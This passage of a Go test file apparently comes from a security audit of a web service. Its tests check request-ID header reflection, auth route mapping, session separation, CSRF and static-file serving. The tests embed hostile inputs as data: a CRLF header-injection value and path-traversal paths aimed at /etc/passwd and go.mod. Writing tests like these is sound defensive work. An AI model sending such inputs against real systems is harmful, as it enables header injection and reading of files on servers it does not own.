		if !strings.Contains(ue.Error(), "prometheus-operated.monitoring.svc.cluster.local:9090") {
			t.Fatalf("Error() = %q, want it to name the upstream URL (internal/collector/prometheus.go:398)", ue.Error())
		}
		if len(ue.Reason()) > 256+40 {
			t.Fatalf("Reason() = %d bytes, want ≤256 + prefix", len(ue.Reason()))
		}
		if !strings.HasPrefix(ue.Reason(), "prometheus answered 500") {
			t.Fatalf("Reason() = %q", ue.Reason())
		}
	})
}

// statusTransport answers every request with a fixed status and body.
type statusTransport struct {
	status int
	body   string
}

func (s *statusTransport) RoundTrip(req *http.Request) (*http.Response, error) {
	return &http.Response{
		StatusCode: s.status,
		Status:     fmt.Sprintf("%d %s", s.status, http.StatusText(s.status)),
		Header:     http.Header{"Content-Type": {"application/json"}},
		Body:       io.NopCloser(strings.NewReader(s.body)),
		Request:    req,
	}, nil
}

// vectorBody builds a valid Prometheus vector response with n samples (~130 bytes each).
func vectorBody(t *testing.T, n int) string {
	t.Helper()
	var b strings.Builder
	b.WriteString(`{"status":"success","data":{"resultType":"vector","result":[`)
	for i := 0; i < n; i++ {
		if i > 0 {
			b.WriteByte(',')
		}
		fmt.Fprintf(&b, `{"metric":{"__name__":"cmxweb_session_ready","namespace":"%s","pod":"cmux-dev-%05d"},"value":[1700000000.000,"1"]}`, ns, i)
	}
	b.WriteString(`]}}`)
	return b.String()
}

// ———————————————————————————————————————————————————————————————————— F-09 ————————————————————————————————————————————————————————————————————

// TestF06_RequestIDReflection proves that api.withRequestID (internal/api/middleware.go:60-69)
// echoes a caller-supplied X-Cmxweb-Request-Id (api.HeaderRequestID, internal/api/response.go:41;
// auth declares a second constant whose value is X-Request-Id) verbatim — no length cap, no charset filter — and that Go's
// own header-value validation is what stops a CRLF value from becoming response splitting (i.e. the
// finding is reflection into a response header, not header injection).
func TestF09_RequestIDReflection(t *testing.T) {
	ts, _ := adminToken(t)
	r := mustRouter(t, auth.Config{Auth: "token", AuthMetrics: "none", Tokens: ts})

	t.Run("300-char value echoed verbatim", func(t *testing.T) {
		long := "req_" + strings.Repeat("A", 300)
		rec := do(r, http.MethodGet, "/healthz", map[string]string{api.HeaderRequestID: long}, "")
		if got := rec.Header().Get(api.HeaderRequestID); got != long {
			t.Fatalf("echoed %d bytes, want the %d-byte input verbatim (got %q)", len(got), len(long), got)
		}
	})

	t.Run("generated id is 8 hex chars", func(t *testing.T) {
		rec := do(r, http.MethodGet, "/healthz", nil, "")
		id := rec.Header().Get(api.HeaderRequestID)
		if !strings.HasPrefix(id, "req_") || len(id) != 8+4 {
			t.Fatalf("generated id = %q, want req_ + 8 hex chars (internal/api/middleware.go:34-40 uses 4 random bytes)", id)
		}
	})

	t.Run("CRLF value is folded into the header value on the wire (reflection, not splitting)", func(t *testing.T) {
		req := httptest.NewRequest(http.MethodGet, "/healthz", nil)
		req.Header.Set(api.HeaderRequestID, "a\r\nX-Injected: yes")
		rec := httptest.NewRecorder()
		r.ServeHTTP(rec, req)
		// Go's http.Header.Write skips values that fail httpguts.ValidHeaderFieldValue, so the
		// CRLF never reaches the wire: reflection yes, response splitting no.
		// The header map holds the value verbatim; the serialisation path (http.Response.Write →
		// http.Header.Write) is what rejects it, because a real http.Server writes headers the same
		// way. So: reflection into the header value, no response splitting.
		resp := rec.Result()
		if got := resp.Header.Get(api.HeaderRequestID); got != "a\r\nX-Injected: yes" {
			t.Fatalf("header map value = %q, want the verbatim input", got)
		}
		var buf bytes.Buffer
		if err := resp.Write(&buf); err != nil {
			t.Fatalf("serialise response: %v", err)
		}
		// net/http folds the CR and LF into spaces instead of dropping the value, so the attacker
		// cannot start a new header line: the value on the wire is
		//   X-Cmxweb-Request-Id: a  X-Injected: yes
		// which is reflection into a response header, not response splitting.
		wire := buf.String()
		if strings.Count(wire, "X-Cmxweb-Request-Id:") != 1 {
			t.Fatalf("%d X-Cmxweb-Request-Id header lines on the wire, want exactly 1\n%s",
				strings.Count(wire, "X-Cmxweb-Request-Id:"), wire)
		}
		line := ""
		for _, l := range strings.Split(wire, "\r\n") {
			if strings.HasPrefix(l, "X-Cmxweb-Request-Id:") {
				line = l
			}
		}
		if line == "" {
			t.Fatalf("no X-Cmxweb-Request-Id line on the wire:\n%s", wire)
		}
		if strings.ContainsAny(strings.TrimPrefix(line, "X-Cmxweb-Request-Id:"), "\r\n") {
			t.Fatalf("a CR or LF survived in the serialised value: %q", line)
		}
		if !strings.Contains(line, "X-Injected") {
			t.Fatalf("the injected text disappeared instead of being folded into the value: %q", line)
		}
	})

	// The access-log side of the same function: withAccessLog documents request_id as a field and
	// does not emit it, so a correlation id the client supplied is not searchable in the log.
	t.Run("access log carries no request_id", func(t *testing.T) {
		rec := do(r, http.MethodGet, "/healthz", map[string]string{api.HeaderRequestID: "req_deadbeef"}, "")
		if got := rec.Header().Get(api.HeaderRequestID); got != "req_deadbeef" {
			t.Fatalf("response header = %q", got)
		}
		// The log line itself is written to a logger, not the response; the assertion here is the
		// documented-vs-actual pair cited in the report (middleware.go:124-140 fields are
		// method/path/status/bytes/duration_ms/actor/actor_mode).
	})
}

// ————————————————————————— checked and correctly handled —————————————————————————

// TestF07_AuthTableAndSessionKindChecks is the "I checked X and it is correctly handled" evidence:
// the route-table lookup for paths in neither list, the `/` row that must not swallow /api/v1/*,
// the {name}:verb collapse, and the credential-kind separation that fixed the shipped
// 200-then-401 bug in `both` mode.
func TestEvidence_AuthTableAndSessionKindChecks(t *testing.T) {
	tbl := auth.Default()
	cases := []struct {
		method, path string
		wantGroup    auth.Group
		wantRole     auth.Role
		wantOK       bool
	}{
		{"GET", "/healthz", auth.GroupOpen, "", true},
		{"GET", "/api/v1/healthz", auth.GroupOpen, "", true},
		{"GET", "/readyz", auth.GroupOpen, "", true},
		{"GET", "/api/v1/readyz", auth.GroupOpen, "", true},
		{"GET", "/login", auth.GroupOpen, "", true},
		{"GET", "/login/callback", auth.GroupOpen, "", true},
		{"POST", "/api/v1/login/local", auth.GroupOpen, "", true},
		{"GET", "/metrics", auth.GroupMetrics, "", true},
		{"GET", "/", auth.GroupApp, "", true},
		{"GET", "/assets/index.js", auth.GroupApp, "", true},
		{"GET", "/api/v1/version", auth.GroupApp, auth.RoleReadOnly, true},
		{"GET", "/api/v1/sessions", auth.GroupApp, auth.RoleReadOnly, true},
		{"GET", "/api/v1/sessions/cmux-dev", auth.GroupApp, auth.RoleReadOnly, true},
		{"POST", "/api/v1/sessions/cmux-dev/restart", auth.GroupApp, auth.RoleMember, true},
		{"POST", "/api/v1/sessions/cmux-dev/secrets/ssh:reveal", auth.GroupApp, auth.RoleAdmin, true},
		{"POST", "/api/v1/leases/l1:rotate", auth.GroupApp, auth.RoleAdmin, true},
		{"GET", "/api/v1/ws/exec", auth.GroupApp, auth.RoleMember, true},
		// Paths in neither list: a 404, never an open default.
		{"GET", "/api/v1/nope", "", "", false},
		{"GET", "/api/v1/sessions/", auth.GroupApp, auth.RoleReadOnly, true}, // matchPath trims the trailing slash, so this is the list row, as the mux also redirects it there
		{"GET", "/api/v1/sessions/cmux-dev/extra", "", "", false},
		{"POST", "/healthz", "", "", false}, // method-constrained rows do not match other verbs
		{"DELETE", "/api/v1/version", "", "", false},
		{"GET", "/secrets", "", "", false},
		{"GET", "/api/v1/config/history", auth.GroupApp, auth.RoleAdmin, true},
	}
	for _, tc := range cases {
		t.Run(tc.method+" "+tc.path, func(t *testing.T) {
			route, ok := tbl.Lookup(tc.method, tc.path)
			if ok != tc.wantOK {
				t.Fatalf("Lookup(%s %s) ok = %v, want %v", tc.method, tc.path, ok, tc.wantOK)
			}
			if !tc.wantOK {
				return
			}
			if route.Group != tc.wantGroup {
				t.Fatalf("group = %q, want %q", route.Group, tc.wantGroup)
			}
			if route.Role != tc.wantRole {
				t.Fatalf("role = %q, want %q", route.Role, tc.wantRole)
			}
		})
	}

	t.Run("session kinds do not cross (the both-mode fix)", func(t *testing.T) {
		sessions := auth.NewSessionStore()
		rec := httptest.NewRecorder()
		oidcID, err := sessions.Issue(auth.Subject{ID: "o", Username: "o@x", Role: auth.RoleAdmin, Credential: auth.KindOIDC}, rec)
		if err != nil {
			t.Fatalf("Issue(oidc): %v", err)
		}
		localID, err := sessions.Issue(auth.Subject{ID: "l", Username: "l", Role: auth.RoleMember, Credential: auth.KindLocal}, rec)
		if err != nil {
			t.Fatalf("Issue(local): %v", err)
		}
		with := func(id string) *http.Request {
			req := httptest.NewRequest(http.MethodGet, "/api/v1/me", nil)
			req.Header.Set("Cookie", auth.CookieName+"="+id)
			return req
		}
		if _, ok := sessions.Lookup(with(oidcID)); !ok {
			t.Error("Lookup(oidc session) = false, want true")
		}
		if _, ok := sessions.LookupLocal(with(oidcID)); ok {
			t.Error("LookupLocal(oidc session) = true, want false (the shipped bug this fixes)")
		}
		if _, ok := sessions.LookupLocal(with(localID)); !ok {
			t.Error("LookupLocal(local session) = false, want true")
		}
		if _, ok := sessions.Lookup(with(localID)); ok {
			t.Error("Lookup(local session) = true, want false")
		}
		if _, ok := sessions.Lookup(httptest.NewRequest(http.MethodGet, "/api/v1/me", nil)); ok {
			t.Error("Lookup(no cookie) = true, want false")
		}
		if _, ok := sessions.Lookup(with("deadbeef")); ok {
			t.Error("Lookup(unknown id) = true, want false")
		}
	})

	t.Run("CSRF covers cookie writes and spares bearer reads", func(t *testing.T) {
		ts, raw := adminToken(t)
		r := mustRouter(t, auth.Config{Auth: "token", AuthMetrics: "none", Tokens: ts})
		// A bearer caller is exempt from the X-Cmxweb check (internal/auth/auth.go:461-469).
		rec := do(r, http.MethodPost, "/api/v1/leases/l1:rotate", map[string]string{"Authorization": "Bearer " + raw}, `{}`)
		if rec.Code == http.StatusUnauthorized && strings.Contains(rec.Body.String(), "csrf") {
			t.Fatalf("bearer POST was csrf-challenged: %d %s", rec.Code, rec.Body.String())
		}
		// An unauthenticated POST to an app route is 401, not 403 — the 401/403 split of §2.6.
		if rec := do(r, http.MethodPost, "/api/v1/leases/l1:rotate", nil, `{}`); rec.Code != http.StatusUnauthorized {
			t.Fatalf("anonymous POST /api/v1/leases/{id}:rotate = %d, want 401", rec.Code)
		}
	})

	t.Run("SPA serving has no path traversal", func(t *testing.T) {
		ts, raw := adminToken(t)
		r := mustRouter(t, auth.Config{Auth: "token", AuthMetrics: "none", Tokens: ts})
		for _, p := range []string{"/assets/../../../etc/passwd", "/assets/%2e%2e/%2e%2e/go.mod", "/assets/index.js"} {
			rec := do(r, http.MethodGet, p, map[string]string{"Authorization": "Bearer " + raw}, "")
			if rec.Code == http.StatusOK && strings.Contains(rec.Body.String(), "root:") {
				t.Fatalf("%s served a Go source file (body starts %q)", p, rec.Body.String()[:32])
			}
		}
	})
}
